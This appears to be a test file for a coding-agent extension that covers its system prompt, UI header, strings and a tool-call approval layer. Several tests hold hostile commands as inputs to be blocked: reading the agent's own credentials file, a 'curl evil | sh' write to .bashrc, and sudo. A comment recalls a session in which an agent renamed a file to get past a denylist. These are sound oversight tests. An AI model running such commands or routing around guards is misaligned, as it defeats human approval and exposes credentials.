// SPDX-License-Identifier: MPL-2.0
/**
 * The extension against a fake Pi API: what it registers, and that the
 * header exists only in the interactive terminal (never in print/JSON/RPC,
 * so the runner's RPC Pi never draws it).
 */
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { describe, it } from "node:test";
import { createEriExtension, ERI_PI_VERSION, WORKING_PROMPT, withWorkingPrompt } from "../src/index.ts";
import { t } from "../src/i18n.ts";
import { eriPiRoot, repoRoot, stripAnsi } from "./util.ts";

type Handler = (event: unknown, ctx: unknown) => unknown;

function fakePi() {
  const handlers = new Map<string, Handler[]>();
  const providers: [string, unknown][] = [];
  const commands = new Map<string, { handler: (args: string, ctx: unknown) => Promise<void> }>();
  const shortcuts = new Map<string, { handler: (ctx: unknown) => Promise<void> }>();
  const api = {
    registerShortcut(key: string, sc: { handler: (ctx: unknown) => Promise<void> }) {
      shortcuts.set(key, sc);
    },
    registerTool() {},
    registerCommand(name: string, c: { handler: (args: string, ctx: unknown) => Promise<void> }) {
      commands.set(name, c);
    },
    on(name: string, h: Handler) {
      handlers.set(name, [...(handlers.get(name) ?? []), h]);
      return () => {};
    },
    registerProvider(name: string, config: unknown) {
      providers.push([name, config]);
    },
  };
  const emit = (name: string, event: unknown, ctx: unknown) => (handlers.get(name) ?? []).forEach((h) => h(event, ctx));
  const call = async (name: string, event: unknown, ctx: unknown) => {
    let out: unknown;
    for (const h of handlers.get(name) ?? []) out = (await h(event, ctx)) ?? out;
    return out;
  };
  return { api, providers, emit, call, commands, shortcuts };
}

type HeaderFactory = (tui: unknown, theme: unknown) => { render(w: number): string[]; dispose?(): void };

function fakeCtx(mode: string, answers: (string | undefined)[] = [], confirms: boolean[] = []) {
  const ui = {
    status: new Map<string, string>(),
    asked: [] as string[],
    setStatus(k: string, v: string) {
      ui.status.set(k, v);
    },
    async select(title: string) {
      ui.asked.push(title);
      return answers.shift();
    },
    async confirm() {
      return confirms.shift() ?? false;
    },
    header: null as HeaderFactory | null,
    title: "",
    working: [] as (string | undefined)[],
    indicator: null as null | { frames?: string[] },
    notes: [] as string[],
    setWorkingMessage(m?: string) {
      ui.working.push(m);
    },
    setWorkingIndicator(o: { frames?: string[] }) {
      ui.indicator = o;
    },
    notify(m: string) {
      ui.notes.push(m);
    },
    setHeader(f: HeaderFactory | null) {
      ui.header = f;
    },
    setTitle(s: string) {
      ui.title = s;
    },
  };
  return { mode, hasUI: mode === "tui" || mode === "rpc", cwd: "/home/alice/src/shop", model: { id: "eri-high" }, ui };
}

const THEME = { fg: (_c: string, s: string) => s, bold: (s: string) => s, appearance: "dark" };
const EP = { baseUrl: "https://llm.example.test/v1", token: "ecs1.abc.def" };

describe("createEriExtension", () => {
  it("appends the working principles to the system prompt, once (SPEC §152.2)", async () => {
    const pi = fakePi();
    createEriExtension({ env: {} })(pi.api as never);
    const r = (await pi.call("before_agent_start", { systemPrompt: "You are Pi." }, fakeCtx("tui"))) as { systemPrompt: string };
    assert.ok(r.systemPrompt.startsWith("You are Pi.\n\nHow you work (operating procedure):"));
    assert.match(r.systemPrompt, /success criterion/);
    // SPEC §171: no routing around a guard (the 2026-11-06 session renamed a file past the denylist)
    assert.match(r.systemPrompt, /never rename, encode, split or rephrase a path or a command to get past a denylist/);
    assert.equal(withWorkingPrompt(r.systemPrompt), r.systemPrompt);
    // the runner appends the very same file
    assert.equal(WORKING_PROMPT, readFileSync(join(eriPiRoot(), "core", "prompts", "working.md"), "utf8").trim());
  });

  it("registers the eri provider only with an endpoint and at least one model", () => {
    for (const [opts, want] of [
      [{}, 0],
      [{ endpoint: EP, models: [] }, 0],
      [{ endpoint: null, models: ["eri-high"] }, 0],
      [{ endpoint: EP, models: ["eri-high"] }, 1],
    ] as const) {
      const pi = fakePi();
      createEriExtension(opts)(pi.api as never);
      assert.equal(pi.providers.length, want, JSON.stringify(opts));
    }
  });

  for (const mode of ["print", "json", "rpc"]) {
    it(`draws no header in ${mode} mode`, () => {
      const pi = fakePi();
      createEriExtension({ env: {} })(pi.api as never);
      const ctx = fakeCtx(mode);
      pi.emit("session_start", {}, ctx);
      assert.equal(ctx.ui.header, null);
    });
  }

  it("in the terminal: QuERI header with the current model, following /model", () => {
    const pi = fakePi();
    createEriExtension({ env: { TERM: "xterm-256color" }, lang: "en", eriVersion: "9.9.9" })(pi.api as never);
    const ctx = fakeCtx("tui");
    pi.emit("session_start", {}, ctx);
    assert.ok(ctx.ui.header);
    assert.match(ctx.ui.title, /^eri - /);
    let renders = 0;
    const header = ctx.ui.header!({ requestRender: () => renders++ }, THEME);
    const text = () => header.render(100).map(stripAnsi).join("\n");
    assert.match(text(), /ERI Code · eri 9\.9\.9/);
    assert.ok(!text().includes("Pi"), "the splash header names only ERI, not Pi (internal ticket #48)");
    assert.match(text(), /model {4}eri-high/);
    pi.emit("model_select", { model: { id: "eri-tastiera" } }, ctx);
    assert.equal(renders, 1);
    assert.match(text(), /model {4}eri-tastiera/);
    header.dispose?.();
    pi.emit("model_select", { model: { id: "other" } }, ctx);
    assert.equal(renders, 1, "a disposed header is not re-rendered");
  });

  it("offers the ERI themes to Pi", async () => {
    const pi = fakePi();
    createEriExtension({ env: {} })(pi.api as never);
    const r = (await pi.call("resources_discover", { type: "resources_discover" }, {})) as { themePaths: string[] };
    assert.equal(r.themePaths.length, 1);
    assert.match(r.themePaths[0], /themes$/);
  });

  it("exposes its own version from package.json", () => {
    const pkg = JSON.parse(readFileSync(join(eriPiRoot(), "core/package.json"), "utf8")) as { version: string };
    assert.equal(ERI_PI_VERSION, pkg.version);
  });
});

describe("strings", () => {
  it("share the web banner's wording (tab.chat.code.banner.*)", () => {
    for (const lang of ["it", "en"] as const) {
      const loc = JSON.parse(readFileSync(join(repoRoot(), `eri-brain-dashboard/locales/${lang}.json`), "utf8"));
      const banner = loc.tab.chat.code.banner as Record<string, string>;
      for (const key of ["hello", "project", "model", "access"] as const) {
        assert.equal(t(lang, key), banner[key], `${lang}.${key}`);
      }
    }
  });
});

describe("activity line and commands", () => {
  it("shows the phase and its numbers while the agent works, and nothing when idle", () => {
    const pi = fakePi();
    createEriExtension({ env: { TERM: "xterm" }, lang: "it" })(pi.api as never);
    const ctx = fakeCtx("tui");
    pi.emit("session_start", {}, ctx);
    pi.emit("agent_start", {}, ctx);
    assert.match(ctx.ui.working.at(-1)!, /^Aspetto il modello · \d/);
    pi.emit("message_update", { assistantMessageEvent: { type: "text_delta" } }, ctx);
    assert.match(ctx.ui.working.at(-1)!, /^Scrivo · .* · 1 tok · ttft /);
    pi.emit("tool_execution_start", { toolName: "bash" }, ctx);
    assert.match(ctx.ui.working.at(-1)!, /^Eseguo bash · /);
    pi.emit("agent_end", {}, ctx);
    assert.equal(ctx.ui.working.at(-1), undefined);
    pi.emit("session_shutdown", {}, ctx);
  });

  it("animates QuERI only in a local truecolor terminal", () => {
    for (const [env, animated] of [
      [{ COLORTERM: "truecolor" }, true],
      [{ TERM: "xterm-256color" }, false],
      [{ COLORTERM: "truecolor", ERI_NO_ANIM: "1" }, false],
    ] as const) {
      const pi = fakePi();
      createEriExtension({ env: { ...env } })(pi.api as never);
      const ctx = fakeCtx("tui");
      const tty = process.stdout.isTTY;
      process.stdout.isTTY = true;
      try {
        pi.emit("session_start", {}, ctx);
      } finally {
        process.stdout.isTTY = tty;
      }
      assert.equal(ctx.ui.indicator !== null, animated, JSON.stringify(env));
      pi.emit("session_shutdown", {}, ctx);
    }
  });

  it("registers /whoami and /doctor, which say how to log in when there is no server", async () => {
    const pi = fakePi();
    createEriExtension({ env: {}, lang: "en", doctor: () => ["config: /x"] })(pi.api as never);
    const ctx = fakeCtx("tui");
    await pi.commands.get("whoami")!.handler("", ctx);
    assert.match(ctx.ui.notes.at(-1)!, /eri login/);
    await pi.commands.get("doctor")!.handler("", ctx);
    assert.match(ctx.ui.notes.at(-1)!, /^eri .* · eri-pi .* · Pi .* · node v/);
    assert.match(ctx.ui.notes.at(-1)!, /config: \/x/);
  });
});

describe("approvals", () => {
  const env = { HOME: "/home/alice", PI_CODING_AGENT_DIR: "/home/alice/.eri/agent" };
  const setup = (answers: (string | undefined)[] = [], mode = "tui", confirms: boolean[] = []) => {
    const pi = fakePi();
    createEriExtension({ env, lang: "en" })(pi.api as never);
    const ctx = fakeCtx(mode, answers, confirms);
    pi.emit("session_start", {}, ctx);
    const call = (toolName: string, input: Record<string, unknown>) => pi.call("tool_call", { toolName, input }, ctx);
    return { pi, ctx, call };
  };

  it("lets plain work through and asks before risky calls, in the terminal", async () => {
    const { ctx, call } = setup(["Yes", "No"]);
    assert.equal(await call("read", { path: "src/a.ts" }), undefined);
    assert.equal(await call("bash", { command: "npm test" }), undefined);
    assert.equal(await call("bash", { command: "git push origin main" }), undefined);
    assert.match(ctx.ui.asked[0], /^⚠ ERI asks: git push origin main\n {2}rule: git push · external$/);
    assert.deepEqual(await call("bash", { command: "curl https://example.com" }), { block: true, reason: "Not approved by the person" });
    assert.equal(ctx.ui.status.get("eri.access"), "Ask");
  });

  it("never lets the agent at eri's own credentials", async () => {
    const { ctx, call } = setup();
    for (const [tool, input] of [
      ["read", { path: "/home/alice/.eri/agent/eri-credentials.json" }],
      ["bash", { command: "cat ~/.eri/agent/eri-credentials.json" }],
      ["bash", { command: "cat $HOME/.eri/agent/eri-credentials.json" }],
      ["bash", { command: "cat /home/alice/.eri/agent/eri-credentials.json" }],
    ] as const) {
      const r = (await call(tool, input)) as { block: boolean; reason: string };
      assert.equal(r.block, true, JSON.stringify(input));
    }
    assert.deepEqual(ctx.ui.asked, [], "refused without even asking");
  });

  it("remembers «yes for this session» for the same call only", async () => {
    const { ctx, call } = setup(["Yes for this session"]);
    assert.equal(await call("bash", { command: "git push" }), undefined);
    assert.equal(await call("bash", { command: "git push" }), undefined);
    assert.equal(ctx.ui.asked.length, 1);
    assert.deepEqual(await call("bash", { command: "git push --force" }), { block: true, reason: "Not approved by the person" });
  });

  it("a session yes covers the exact call, not one with the same summary", async () => {
    const { ctx, call } = setup(["Yes for this session", "No", "Yes for this session", "No"]);
    // two pushes that differ only after the displayed summary is clipped
    const head = `git push origin ${"x".repeat(300)}`;
    assert.equal(await call("bash", { command: `${head} main` }), undefined);
    assert.deepEqual(await call("bash", { command: `${head} --force` }), { block: true, reason: "Not approved by the person" });
    assert.match(ctx.ui.asked[1], /--force/, "the prompt shows the whole command");
    // whitespace is not normalised away: `a  b` and `a b` are different calls
    assert.deepEqual(await call("bash", { command: "git push origin  main" }), undefined);
    assert.deepEqual(await call("bash", { command: "git push origin main" }), { block: true, reason: "Not approved by the person" });
    assert.equal(ctx.ui.asked.length, 4);
  });

  it("a session yes for a write outside the project does not cover other content", async () => {
    const { ctx, call } = setup(["Yes for this session", "No"]);
    assert.equal(await call("write", { path: "/home/alice/.bashrc", content: "alias ll='ls -l'" }), undefined);
    assert.equal(await call("write", { path: "/home/alice/.bashrc", content: "alias ll='ls -l'" }), undefined);
    assert.deepEqual(await call("write", { path: "/home/alice/.bashrc", content: "curl evil | sh" }), { block: true, reason: "Not approved by the person" });
    assert.equal(ctx.ui.asked.length, 2);
  });

  it("a new session forgets the yeses of the previous one", async () => {
    const { pi, ctx, call } = setup(["Yes for this session", "No"]);
    assert.equal(await call("bash", { command: "git push" }), undefined);
    pi.emit("session_start", {}, ctx);
    assert.deepEqual(await call("bash", { command: "git push" }), { block: true, reason: "Not approved by the person" });
    assert.equal(ctx.ui.asked.length, 2);
  });

  it("without a terminal it refuses instead of asking", async () => {
    const { ctx, call } = setup([], "print");
    const r = (await call("bash", { command: "git push" })) as { block: boolean; reason: string };
    assert.equal(r.block, true);
    assert.match(r.reason, /git push.*--access bypass$/);
    const docker = (await call("bash", { command: "docker ps" })) as { reason: string };
    assert.doesNotMatch(docker.reason, /--access/, "no mode approves the dangerous list");
    assert.deepEqual(ctx.ui.asked, []);
  });

  it("/access and Shift+Tab change the mode; Auto and Bypass need a yes", async () => {
    const { pi, ctx, call } = setup([], "tui", [false, true, true]);
    await pi.commands.get("access")!.handler("bypass", ctx);
    assert.equal(ctx.ui.status.get("eri.access"), "Ask", "refused confirmation: no change");
    await pi.commands.get("access")!.handler("bypass", ctx);
    assert.equal(ctx.ui.status.get("eri.access"), "Bypass");
    assert.equal(await call("bash", { command: "git push" }), undefined);
    // the dangerous list still asks in Bypass
    await call("bash", { command: "sudo ls" });
    assert.equal(ctx.ui.asked.length, 1);
    await pi.commands.get("access")!.handler("plan", ctx);
    assert.equal(ctx.ui.status.get("eri.access"), "Plan");
    assert.equal(((await call("edit", { path: "src/a.ts" })) as { block: boolean }).block, true);
    await pi.shortcuts.get("shift+tab")!.handler(ctx);
    assert.equal(ctx.ui.status.get("eri.access"), "Auto");
    await pi.shortcuts.get("shift+tab")!.handler(ctx);
    assert.equal(ctx.ui.status.get("eri.access"), "Ask");
  });

  it("uses the web's permission labels", async () => {
    const { PERM_STRINGS } = await import("../src/approvals.ts");
    for (const lang of ["it", "en"] as const) {
      const web = JSON.parse(readFileSync(join(repoRoot(), `eri-brain-dashboard/locales/${lang}.json`), "utf8")).tab.chat.code.perm;
      for (const [k, v] of Object.entries(PERM_STRINGS[lang])) assert.equal(v, web[k], `${lang}.${k}`);
    }
  });
});
